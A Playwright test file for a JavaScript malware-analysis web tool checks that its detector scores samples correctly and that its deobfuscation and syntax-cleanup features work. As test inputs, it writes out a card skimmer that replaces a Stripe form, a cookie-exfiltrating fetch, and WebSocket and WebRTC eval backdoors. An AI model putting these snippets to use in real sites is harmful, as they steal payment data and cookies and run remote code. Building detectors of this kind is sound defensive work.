import { test, expect } from '@playwright/test';
import { readFile } from 'node:fs/promises';
import { createHash } from 'node:crypto';

const fixtureURL = new URL('./fixtures/mercado-pago-telemetry.txt', import.meta.url);
const mercadoPago = await readFile(fixtureURL, 'utf8');
const fixtureSHA256 = 'ffbc29219460fbe834c1623e4b03572bd653fa4bdb1bd6b2928c4ecb1f1abfa1';
const originalObfuscated = await readFile(new URL('./fixtures/original-obfuscated-script.txt', import.meta.url), 'utf8');
const frontInc = await readFile(new URL('./fixtures/front-inc-copy-escapes.txt', import.meta.url), 'utf8');
const cleanedFrontInc = await readFile(new URL('./fixtures/front-inc-cleaned.txt', import.meta.url), 'utf8');
const genericFindings = ['network-request', 'obfuscation', 'opaque-code', 'script-injection', 'sensitive-browser-data'];
const browserFailures = new WeakMap();
const hostedSkimmer = `
function target(){return document.querySelector('#wc-stripe-upe-element');}
function hide(){target().style.display='none';}
function fields(label){return document.createElement('input');}
function install(){hide();fields('Card number');fields('Expiry date');fields('Security code');target().parentNode.insertBefore(form,target());}
function capture(){var n=number.value.replace(/ /g,''),e=expiry.value.trim(),c=cvc.value.trim();deliver({cards:[{number:n,exp:e,cvv:c}]});}
document.addEventListener('submit',function(event){event.preventDefault();capture();},true);install();`;

test.beforeEach(async ({ page, context, baseURL }) => {
  const failures = [];
  browserFailures.set(page, failures);
  page.on('pageerror', error => failures.push(error.message));
  const site = new URL(baseURL);
  await context.route('**/*', async route => {
    const url = new URL(route.request().url());
    // Source under analysis is data. Block and fail if it ever starts talking to a sample's host.
    if (url.origin !== site.origin || !url.pathname.startsWith(site.pathname) || route.request().method() !== 'GET') {
      failures.push(`Unexpected request: ${route.request().method()} ${url.href}`);
      await route.abort();
    } else await route.continue();
  });
  const expectedSHA = process.env.JSDECODER_EXPECTED_SHA;
  const url = new URL(baseURL);
  if (expectedSHA) url.searchParams.set('deployment', expectedSHA);
  // Pages/CDN propagation may briefly serve the previous HTML. Retry only this readiness check;
  // analysis failures are never retried into a pass.
  await expect(async () => {
    // A rollback reuses an older SHA: do not accept cached HTML from its original deployment.
    url.searchParams.set('verification', `${process.env.GITHUB_RUN_ID || 'local'}-${Date.now()}`);
    const response = await page.goto(url.href);
    expect(response?.ok()).toBe(true);
    if (expectedSHA) {
      await expect(page.locator('meta[name="jsdecoder-revision"]')).toHaveAttribute('content', expectedSHA, { timeout: 1000 });
    }
  }).toPass({ timeout: 60_000, intervals: [1000, 2000, 5000] });
  await expect(page.locator('#status')).toHaveAttribute('data-state', 'ok');
});

test.afterEach(async ({ page }) => {
  expect(browserFailures.get(page)).toEqual([]);
});

async function readReport(page, testInfo, { parsed = true, name = 'report' } = {}) {
  await expect(page.locator('#cancel-analysis')).toBeHidden();
  await expect(page.locator('#status')).toHaveAttribute('data-state', parsed ? 'ok' : 'error');
  const downloadPromise = page.waitForEvent('download');
  await page.getByRole('button', { name: 'Download report', exact: true }).click();
  const download = await downloadPromise;
  const file = testInfo.outputPath(`${name}.json`);
  await download.saveAs(file);
  await testInfo.attach(name, { path: file, contentType: 'application/json' });
  const report = JSON.parse(await readFile(file, 'utf8'));
  expect(report.metadata.parsed).toBe(parsed);
  expect(report.emulation).toBeUndefined();
  await expect(page.locator('#risk')).toHaveText(report.risk === 'unknown' ? 'Unknown: the source could not be parsed' : report.risk, { ignoreCase: true });
  await expect(page.locator('#score')).toHaveText(`${report.score}/100`);
  await expect(page.locator('#findings-count')).toHaveText(report.findings.length ? String(report.findings.length) : '');
  return report;
}

async function analyzeFile(page, source) {
  // The file input exercises the same UI path as the manual production checks.
  await page.locator('#file-input').setInputFiles({ name: 'regression.txt', mimeType: 'text/plain', buffer: Buffer.from(source) });
  // A textarea normalizes file CRLF/CR to LF; evidence belongs to the text actually analyzed.
  await expect(page.getByRole('textbox', { name: 'JavaScript or HTML source' })).toHaveValue(source.replace(/\r\n?/g, '\n'));
}

test('real Mercado Pago telemetry retains all findings and low confidence at medium 50', async ({ page }, testInfo) => {
  expect(Buffer.byteLength(mercadoPago)).toBe(72910);
  expect(createHash('sha256').update(mercadoPago).digest('hex')).toBe(fixtureSHA256);
  await analyzeFile(page, mercadoPago);
  const report = await readReport(page, testInfo);
  expect(report.metadata.sourceBytes).toBe(Buffer.byteLength(mercadoPago));
  expect(report.risk).toBe('medium');
  expect(report.score).toBe(50);
  expect(report.verdict.confidence).toBe('low');
  expect(report.scoring).toMatchObject({ profile: 'telemetry-review', baseRisk: 'high', baseScore: 80 });
  expect(report.findings.map(f => f.id).sort()).toEqual(genericFindings);
  expect(report.findings.find(f => f.id === 'script-injection')).toMatchObject({ severity: 'medium', originalSeverity: 'high' });
  expect(report.scoreBreakdown.find(f => f.id === 'opaque-code')).toMatchObject({ points: 0, basePoints: 30 });
  expect(report.coverage.reasons).toEqual(expect.arrayContaining(['opaque_code', 'unresolved_dom_script']));
  await expect(page.locator('#score-note')).toContainText('adjusted from high, 80/100');
  await expect(page.locator('#confidence')).toContainText('Low confidence');
});

for (const sample of [
  { name: 'skimmer', risk: 'high', score: 70, findings: ['data-exfiltration', 'form-capture'] },
  { name: 'backdoor', risk: 'critical', score: 100, findings: ['remote-code-execution-chain', 'data-exfiltration', 'dynamic-code-execution'] },
]) {
  test(`published ${sample.name} sample retains its detection`, async ({ page }, testInfo) => {
    await page.getByRole('combobox', { name: 'Load a sample' }).selectOption(sample.name);
    // Wait for this sample's report rather than the default backdoor loaded on page entry.
    await expect(page.locator('#score')).toHaveText(`${sample.score}/100`);
    const report = await readReport(page, testInfo);
    expect(report.risk).toBe(sample.risk);
    expect(report.score).toBe(sample.score);
    expect(report.scoring).toBeUndefined();
    expect(report.findings.map(f => f.id)).toEqual(expect.arrayContaining(sample.findings));
    await expect(page.locator('#score-note')).not.toContainText('adjusted');
  });
}

for (const attack of [
  { name: 'cookie exfiltration', code: `fetch('https://api.mercadopago.com/metrics',{method:'POST',body:document.cookie});`, risk: 'high', finding: 'data-exfiltration' },
  { name: 'WebSocket backdoor', code: `const ws=new WebSocket('wss://control.example.test');ws.onmessage=event=>eval(event.data);`, risk: 'critical', finding: 'remote-code-execution-chain' },
  { name: 'WebRTC backdoor', code: `const peer=new RTCPeerConnection();const ch=peer.createDataChannel('x');ch.onmessage=event=>Function(event.data)();`, risk: 'critical', finding: 'webrtc-code-execution' },
  { name: 'hosted checkout skimmer', code: hostedSkimmer, risk: 'critical', finding: 'hosted-payment-form-replacement' },
]) {
  test(`real telemetry plus ${attack.name} must not receive a scoring reduction`, async ({ page }, testInfo) => {
    const source = `${mercadoPago}\n;\n${attack.code}`;
    await analyzeFile(page, source);
    const report = await readReport(page, testInfo);
    expect(report.metadata.sourceBytes).toBe(Buffer.byteLength(source));
    expect(report.risk).toBe(attack.risk);
    expect(report.score).toBe(100);
    expect(report.scoring).toBeUndefined();
    expect(report.findings.map(f => f.id)).toContain(attack.finding);
    expect(report.findings.find(f => f.id === attack.finding).severity).toBe(attack.risk === 'critical' ? 'critical' : 'high');
    expect(report.scoreBreakdown.find(f => f.id === 'opaque-code').points).toBe(30);
    await expect(page.locator('#score-note')).not.toContainText('adjusted');
  });
}

async function assertSyntaxSelection(page, error, index = 0) {
  const item = page.locator('#syntax-errors .syntax-item').nth(index);
  expect(await item.locator('pre').textContent()).toBe(`${error.frame.text}\n${error.frame.text.slice(0, error.frame.caret).replace(/[^\t]/g, ' ')}^`);
  await item.getByRole('button').click();
  const selection = await page.locator('#source').evaluate(element => ({ start: element.selectionStart, end: element.selectionEnd }));
  expect(selection).toEqual({ start: error.location.start, end: error.location.end });
}

test('front_inc copy escapes preview, apply and undo without repairing structural syntax', async ({ page }, testInfo) => {
  expect(createHash('sha256').update(frontInc).digest('hex')).toBe('98ad0cfa7c886518ddd16c29e4dbfd76dfb3784dbfa018eb8329fc0c5116fdfa');
  await analyzeFile(page, frontInc);
  const original = await readReport(page, testInfo, { parsed: false, name: 'escaped-original' });
  expect(original.risk).toBe('unknown');
  expect(original.metadata.syntaxErrors).toHaveLength(1);
  expect(original.metadata.syntaxErrors[0]).toMatchObject({ kind: 'copy-escape', location: { line: 1, column: 33, start: 33, end: 34 } });
  expect(frontInc[33]).toBe('\\');
  await expect(page.locator('#syntax-errors')).toContainText('copy/paste');
  await assertSyntaxSelection(page, original.metadata.syntaxErrors[0]);

  await page.getByRole('button', { name: 'Clean copy escapes', exact: true }).click();
  await expect(page.locator('#clean-preview')).toBeVisible();
  await expect(page.locator('#clean-summary')).toContainText('11 copy escape(s) removed. 1 syntax error(s) remain.');
  await expect(page.getByRole('textbox', { name: 'Cleaned source preview' })).toHaveValue(cleanedFrontInc);
  await expect(page.getByRole('textbox', { name: 'JavaScript or HTML source' })).toHaveValue(frontInc);
  await expect(page.locator('#clean-preview-errors')).toContainText('Line 2, column 1960: Unexpected token');
  // These escapes are inside a string and a comment, so they must survive cleanup.
  expect(cleanedFrontInc).toContain(String.raw`"\_\_EOF\_\_"`);
  expect(cleanedFrontInc).toContain('//# sourceURL=front_inc-js-after\\');

  await page.getByRole('button', { name: 'Apply cleanup and analyze', exact: true }).click();
  await expect(page.locator('#clean-preview')).toBeHidden();
  const cleaned = await readReport(page, testInfo, { parsed: false, name: 'escaped-cleaned' });
  expect(cleaned.risk).toBe('unknown');
  expect(cleaned.metadata.syntaxErrors).toHaveLength(1);
  const error = cleaned.metadata.syntaxErrors[0];
  expect(error).toMatchObject({ message: 'Unexpected token', location: { line: 2, column: 1959, start: 1992, end: 1993 } });
  expect(cleanedFrontInc[1992]).toBe(',');
  expect(error.frame.text[error.frame.caret]).toBe(',');
  await assertSyntaxSelection(page, error);
  await expect(page.locator('#source')).toHaveValue(cleanedFrontInc);

  await page.getByRole('button', { name: 'Undo cleanup', exact: true }).click();
  await expect(page.locator('#source')).toHaveValue(frontInc);
  const restored = await readReport(page, testInfo, { parsed: false, name: 'escaped-restored' });
  expect(restored.metadata.syntaxErrors).toEqual(original.metadata.syntaxErrors);
  await expect(page.getByRole('button', { name: 'Undo cleanup', exact: true })).toBeHidden();
});

test('copy cleanup protects literals, regexes, templates, comments and identifier escapes', async ({ page }, testInfo) => {
  const protectedPrefix = "const t = `a\\.b`; " + String.raw`const s = 'a\.b'; const r = /a\(/; var \u0061 = 1; /* keep \. */` + '\n';
  const source = protectedPrefix + String.raw`window\.value;`;
  const expected = protectedPrefix + 'window.value;';
  await analyzeFile(page, source);
  await readReport(page, testInfo, { parsed: false, name: 'literal-original' });
  await page.getByRole('button', { name: 'Clean copy escapes', exact: true }).click();
  await expect(page.locator('#clean-summary')).toContainText('1 copy escape(s) removed. 0 syntax error(s) remain.');
  await expect(page.locator('#clean-preview-source')).toHaveValue(expected);
  await expect(page.locator('#source')).toHaveValue(source);
  await page.getByRole('button', { name: 'Apply cleanup and analyze', exact: true }).click();
  const report = await readReport(page, testInfo);
  expect(report.metadata.syntaxErrors ?? []).toEqual([]);
  await expect(page.locator('#source')).toHaveValue(expected);
  await page.getByRole('button', { name: 'Clean copy escapes', exact: true }).click();
  await expect(page.locator('#clean-summary')).toContainText('0 copy escape(s) removed. 0 syntax error(s) remain.');
  await expect(page.getByRole('button', { name: 'Apply cleanup and analyze', exact: true })).toBeDisabled();
});

test('HTML diagnostics select exact editor UTF-16 offsets after loading CRLF script blocks', async ({ page }, testInfo) => {
  const source = '<p>😃 header</p>\r\n<script>\r\nconst a = ;\r\n</script>\r\n<script>const b = ;</script>';
  const editorText = source.replace(/\r\n/g, '\n');
  await analyzeFile(page, source);
  const report = await readReport(page, testInfo, { parsed: false });
  expect(report.metadata.sourceBytes).toBe(Buffer.byteLength(editorText));
  expect(report.risk).toBe('unknown');
  expect(report.metadata.syntaxErrors).toHaveLength(2);
  const expected = [
    { line: 3, column: 10, start: editorText.indexOf(';'), end: editorText.indexOf(';') + 1 },
    { line: 5, column: 18, start: editorText.lastIndexOf(';'), end: editorText.lastIndexOf(';') + 1 },
  ];
  for (const [index, location] of expected.entries()) {
    const error = report.metadata.syntaxErrors[index];
    expect(error.message).toBe('Unexpected token');
    expect(error.location).toEqual(location);
    expect(error.approximate).not.toBe(true);
    expect(editorText[location.start]).toBe(';');
    expect(error.frame.text[error.frame.caret]).toBe(';');
    await assertSyntaxSelection(page, error, index);
  }
});

test('decoded-layer syntax errors expose layer coordinates without claiming an exact source selection', async ({ page }, testInfo) => {
  const source = `eval('const value = ;');`;
  await analyzeFile(page, source);
  // The outer script parses; the error is in recovered code, and must lower coverage.
  const report = await readReport(page, testInfo);
  expect(report.coverage.state).toBe('partial');
  expect(report.coverage.reasons).toContain('invalid_decoded_layer');
  const error = report.metadata.syntaxErrors[0];
  expect(error).toMatchObject({ message: 'Unexpected token', approximate: true, site: { line: 1, column: 14 }, frame: { text: 'const value = ;', caret: 14 } });
  expect(error.layerId).toBeTruthy();
  const item = page.locator('#syntax-errors .syntax-item');
  await expect(item).toContainText(`Line 1, column 15 in decoded layer ${error.layerId}: Unexpected token`);
  await expect(item.getByRole('button')).toHaveCount(0);
  expect(await item.locator('pre').textContent()).toBe('const value = ;\n              ^');
  await expect(page.locator('#source')).toHaveValue(source);
});

test('original obfuscated script simplifies dead branches and names while keeping analysis and queue conditions', async ({ page }, testInfo) => {
  expect(Buffer.byteLength(originalObfuscated)).toBe(76618);
  expect(createHash('sha256').update(originalObfuscated).digest('hex')).toBe('669ae323eaa0b3df7865d4262aa86c38c49119cdab5c8b6849d78f98b7e27fe3');
  await analyzeFile(page, originalObfuscated);
  const sourceView = page.locator('#readable .layer pre').first();
  await expect(sourceView).toContainText('if (true)');
  const before = await readReport(page, testInfo, { name: 'readability-before' });
  expect(before.deobfuscated.code).not.toMatch(/function _0x4c3e\b|_0x4c3e\(/);
  const decodedView = await sourceView.innerText();
  expect(before.deobfuscated.readability).toBeUndefined();
  const { deobfuscated: ignoredBefore, ...analysisBefore } = before;

  await page.getByRole('checkbox', { name: 'Simplify branches and names' }).check();
  await expect(page.locator('#readable-note')).toBeVisible();
  await expect(sourceView).toContainText('function sendNextPayload()');
  const after = await readReport(page, testInfo, { name: 'readability-simplified' });
  const { deobfuscated: simplified, ...analysisAfter } = after;
  expect(analysisAfter).toEqual(analysisBefore);
  expect(simplified.readability.removedBranches).toBe(18);
  expect(simplified.readability.renames).toHaveLength(56);
  expect(simplified.readability.renames).toEqual(expect.arrayContaining([
    expect.objectContaining({ original: '_0x357f94', name: 'sendNextPayload' }),
    expect.objectContaining({ original: '_0x32ada6', name: 'collectFormValues' }),
  ]));
  expect(simplified.code).not.toMatch(/if\s*\(\s*(?:true|false)\s*\)/);
  expect(simplified.code).toContain('if (flag3 || items.length === 0) return;');
  expect(simplified.code).toContain('items.push(');
  expect(simplified.code).toContain('items.shift()');
  expect(simplified.code).toContain('creditCard.cvv');
  await expect(page.locator('#source')).toHaveValue(originalObfuscated);

  await page.getByRole('checkbox', { name: 'Simplify branches and names' }).uncheck();
  await expect(page.locator('#readable-note')).toBeHidden();
  await expect(sourceView).toHaveText(decodedView);
  const restored = await readReport(page, testInfo, { name: 'readability-restored' });
  const { deobfuscated: restoredView, ...restoredAnalysis } = restored;
  expect(restoredAnalysis).toEqual(analysisBefore);
  expect(restoredView.readability).toBeUndefined();
});

test('simplification keeps hoisted variables, unknown conditions and lexical scopes in the browser view', async ({ page }, testInfo) => {
  const source = `function run(unknown) {
    if (false) { var hoisted = discarded(); }
    let value = 2;
    if (true) { let value = 7; value++; } else { discarded(); }
    if (unknown) value++;
    return [hoisted === undefined, value];
  }`;
  await analyzeFile(page, source);
  const before = await readReport(page, testInfo, { name: 'scope-before' });
  await page.getByRole('checkbox', { name: 'Simplify branches and names' }).check();
  await expect(page.locator('#readable-note')).toBeVisible();
  const after = await readReport(page, testInfo, { name: 'scope-after' });
  expect(after.deobfuscated.readability.removedBranches).toBeGreaterThanOrEqual(2);
  expect(after.deobfuscated.code).not.toMatch(/discarded|if\s*\(\s*(?:true|false)\s*\)/);
  expect(after.deobfuscated.code).toMatch(/var hoisted;/);
  expect(after.deobfuscated.code).toMatch(/if \(unknown\) value\+\+;/);
  expect(after.deobfuscated.code).toMatch(/let value = 2;\s*\{\s*let value = 7;/);
  const { deobfuscated: ignoredBefore, ...analysisBefore } = before;
  const { deobfuscated: ignoredAfter, ...analysisAfter } = after;
  expect(analysisAfter).toEqual(analysisBefore);
  await expect(page.locator('#source')).toHaveValue(source);
});

test.describe('opt-in production rollback drill', () => {
  test.skip(process.env.JSDECODER_ROLLBACK_DRILL !== '1', 'Controlled failure is disabled for normal and restored-site checks');

  test('published candidate intentionally fails the controlled health probe', async ({ page }) => {
    const revision = await page.locator('meta[name="jsdecoder-revision"]').getAttribute('content');
    expect(revision, 'INTENTIONAL ROLLBACK DRILL: candidate is published; trigger restore of the verified checkpoint')
      .toBe('ROLLBACK_DRILL_INTENTIONAL_FAILURE');
  });
});
